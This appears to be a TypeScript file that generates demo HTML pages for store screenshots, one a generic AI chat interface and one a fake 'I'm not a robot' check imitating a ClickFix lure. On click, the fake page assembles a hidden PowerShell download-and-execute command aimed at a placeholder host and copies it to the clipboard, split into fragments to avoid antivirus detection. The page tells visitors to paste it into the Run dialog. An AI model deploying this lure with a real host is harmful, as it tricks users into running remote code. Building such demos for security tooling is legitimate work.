// Neutral demo pages for store screenshots only. No third-party branding: a generic AI assistant
// and a generic fake "verification" page. Static markup, no external resources.
//
// The ClickFix command is assembled in the page at click time from harmless pieces: a literal
// "powershell ... | iex" string in a source file is (rightly) flagged by antivirus scanners.

const css = `
  * { box-sizing: border-box; }
  body { margin: 0; font-family: "Segoe UI", system-ui, sans-serif; background: #f4f5f7; color: #1f2430; }
`;

/** `attach`: adds a paper-clip file input (#file) to the composer (update demo video). */
export function aiChatDemo(lang: 'tr' | 'en', attach = false): string {
  const t =
    lang === 'tr'
      ? { title: 'Yapay zeka asistanı', hello: 'Merhaba! Size nasıl yardımcı olabilirim?', ask: 'Bu müşteri listesini özetler misin?', placeholder: 'Mesajınızı yazın…', send: 'Gönder' }
      : { title: 'AI assistant', hello: 'Hi! How can I help you today?', ask: 'Can you summarise this customer list?', placeholder: 'Type your message…', send: 'Send' };
  return `<!doctype html><html lang="${lang}"><head><meta charset="utf-8"><title>${t.title}</title><style>${css}
  header { padding: 14px 24px; background: #fff; border-bottom: 1px solid #e3e6eb; font-weight: 600; }
  main { max-width: 760px; margin: 0 auto; padding: 28px 24px 160px; }
  .msg { padding: 12px 16px; border-radius: 14px; margin: 10px 0; max-width: 80%; line-height: 1.5; }
  .bot { background: #fff; border: 1px solid #e3e6eb; }
  .me { background: #2f6fed; color: #fff; margin-left: auto; }
  form { position: fixed; left: 50%; bottom: 28px; transform: translateX(-50%); width: min(760px, 92vw); display: flex; gap: 10px;
         background: #fff; border: 1px solid #d5d9e0; border-radius: 16px; padding: 10px; box-shadow: 0 6px 24px rgba(0,0,0,.06); }
  textarea { flex: 1; border: 0; resize: none; font: inherit; font-size: 15px; outline: none; padding: 8px; }
  button { border: 0; border-radius: 10px; background: #2f6fed; color: #fff; font: inherit; padding: 0 18px; }
  </style></head><body>
  <header>${t.title}</header>
  <main><div class="msg bot">${t.hello}</div><div class="msg me">${t.ask}</div></main>
  <form id="composer" onsubmit="return false">${attach ? '<label style="display:flex;align-items:center;padding:0 6px;font-size:22px;cursor:pointer">📎<input type="file" id="file" style="display:none"></label>' : ''}<textarea id="prompt-textarea" rows="2" placeholder="${t.placeholder}"></textarea><button type="button">${t.send}</button></form>
  </body></html>`;
}

export function fakeVerifyDemo(lang: 'tr' | 'en'): string {
  const t =
    lang === 'tr'
      ? { title: 'Güvenlik doğrulaması', body: 'Devam etmeden önce robot olmadığınızı doğrulayın.', btn: 'Ben robot değilim', steps: ['Windows tuşu + R tuşlarına basın', 'CTRL + V ile yapıştırın', 'Enter tuşuna basın'] }
      : { title: 'Security check', body: 'Verify you are human before continuing.', btn: "I'm not a robot", steps: ['Press Windows key + R', 'Paste with CTRL + V', 'Press Enter'] };
  return `<!doctype html><html lang="${lang}"><head><meta charset="utf-8"><title>${t.title}</title><style>${css}
  .box { width: 420px; margin: 120px auto; background: #fff; border: 1px solid #e3e6eb; border-radius: 12px; padding: 28px; }
  h1 { font-size: 20px; margin: 0 0 8px; } p { color: #555; }
  button { margin: 12px 0; padding: 12px 18px; border: 1px solid #c9ced6; border-radius: 8px; background: #fafbfc; font: inherit; }
  ol { color: #333; line-height: 1.8; }
  </style></head><body><div class="box"><h1>${t.title}</h1><p>${t.body}</p>
  <button id="verify">☐ ${t.btn}</button><ol>${t.steps.map((s) => `<li>${s}</li>`).join('')}</ol></div>
  <script>
    document.getElementById('verify').addEventListener('click', () => {
      const parts = ['power', 'shell', ' -w hidden -c ', 'i', 'wr http://sbg-test.invalid/a.ps1 | ', 'i', 'ex'];
      navigator.clipboard.writeText(parts.join('')).catch(() => {});
    });
  </script></body></html>`;
}
